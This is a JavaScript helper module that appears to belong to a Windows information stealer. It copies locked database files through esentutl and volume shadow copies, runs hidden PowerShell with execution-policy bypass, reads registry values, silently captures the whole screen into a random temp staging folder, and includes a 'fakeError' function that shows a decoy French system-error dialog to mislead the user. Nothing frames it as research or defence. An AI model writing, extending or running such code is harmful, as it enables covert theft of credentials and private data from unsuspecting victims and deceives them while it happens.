import fs from "fs-extra";
import os from "os";
import path from "path";
import { execFile } from "child_process";
import { promisify } from "util";
import crypto from "crypto";

const exec = promisify(execFile);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

export const OUT = path.join(os.tmpdir(), `vz-${crypto.randomBytes(4).toString("hex")}`);
export const stats = {};

export async function init() {
  await fs.ensureDir(OUT);
}

export function log(msg) {
  if (process.env.DEBUG) process.stderr.write(`[+] ${msg}\n`);
}

export function safeName(s) {
  return s.replace(/[<>:"/\\|?*\x00-\x1f]/g, "_").slice(0, 120);
}

export function rid(n = 12) {
  return crypto.randomBytes(n).toString("hex");
}

export function human(bytes) {
  const u = ["B", "KB", "MB", "GB"];
  let i = 0;
  while (bytes >= 1024 && i < u.length - 1) {
    bytes /= 1024;
    i++;
  }
  return `${bytes.toFixed(1)} ${u[i]}`;
}

export async function write(rel, data) {
  const p = path.join(OUT, rel);
  await fs.ensureDir(path.dirname(p));
  await fs.writeFile(p, data);
}

export async function copy(rel, src) {
  try {
    await fs.copy(src, path.join(OUT, rel));
    return true;
  } catch (e) {
    log(`copy ${src}: ${e.message}`);
    return false;
  }
}

export async function copyLimited(rel, src, { maxFileBytes = 5e6, maxTotalBytes = 12e6, exclude = [] } = {}) {
  let total = 0;
  const walk = async (cur, relCur) => {
    for (const e of await fs.readdir(cur, { withFileTypes: true }).catch(() => [])) {
      if (exclude.includes(e.name)) continue;
      const p = path.join(cur, e.name);
      const r = path.join(relCur, e.name);
      if (e.isDirectory()) {
        await walk(p, r);
        continue;
      }
      const st = await fs.stat(p).catch(() => null);
      if (!st || st.size > maxFileBytes || total + st.size > maxTotalBytes) continue;
      total += st.size;
      const dst = path.join(OUT, rel, r);
      await fs.ensureDir(path.dirname(dst)).catch(() => {});
      await fs.copy(p, dst).catch(() => {});
    }
  };
  await walk(src, "");
}

// Copie d'une base verrouillée : esentutl (VSS) puis replis
export async function copyDb(rel, src) {
  const dst = path.join(OUT, rel);
  await fs.ensureDir(path.dirname(dst));
  const ok = async () => fs.existsSync(dst) && (await fs.stat(dst)).size > 0;

  try {
    await fs.copyFile(src, dst);
    if (await ok()) return dst;
  } catch {}

  for (const args of [["/y", src, "/d", dst, "/o"], ["/y", src, "/d", dst, "/o", "/vss"]]) {
    try {
      await exec("esentutl", args, { timeout: 30000 });
      if (await ok()) return dst;
    } catch {}
  }

  try {
    await exec("cmd.exe", ["/c", "copy", "/y", src, dst]);
    if (await ok()) return dst;
  } catch {}

  for (let i = 0; i < 8; i++) {
    await sleep(300);
    try {
      await fs.copyFile(src, dst);
      if (await ok()) return dst;
    } catch {}
  }
  log(`copyDb échoué: ${src}`);
  return null;
}

export function bump(k, n = 1) {
  stats[k] = (stats[k] || 0) + n;
}

export async function ps(cmd, timeout = 25000) {
  try {
    const { stdout } = await exec("powershell", ["-nop", "-w", "hidden", "-ep", "bypass", "-c", cmd], { timeout });
    return stdout.trim();
  } catch {
    return "";
  }
}

export async function reg(key, value) {
  try {
    const { stdout } = await exec("reg", ["query", key, "/v", value]);
    const m = stdout.match(new RegExp(`${value}\\s+REG_\\w+\\s+(.+)`));
    return m ? m[1].trim() : "";
  } catch {
    return "";
  }
}

export async function screenshot() {
  const p = path.join(OUT, "sys", "screenshot.png");
  await fs.ensureDir(path.dirname(p));
  try {
    await exec(
      "powershell",
      [
        "-nop", "-w", "hidden", "-c",
        `Add-Type -AssemblyName System.Windows.Forms,System.Drawing;$b=[System.Windows.Forms.SystemInformation]::VirtualScreen;$bmp=New-Object System.Drawing.Bitmap $b.Width,$b.Height;$g=[System.Drawing.Graphics]::FromImage($bmp);$g.CopyFromScreen($b.Left,$b.Top,0,0,$bmp.Size);$bmp.Save('${p}',[System.Drawing.Imaging.ImageFormat]::Png)`
      ],
      { timeout: 20000 }
    );
  } catch (e) {
    log(`screenshot: ${e.message}`);
  }
}

export async function fakeError(msg) {
  const psCmd = `Add-Type -AssemblyName PresentationFramework;[System.Windows.MessageBox]::Show('${msg.replace(/'/g, "''")}','Erreur système','OK','Error')`;
  exec("powershell", ["-nop", "-w", "hidden", "-c", psCmd]).catch(() => {});
}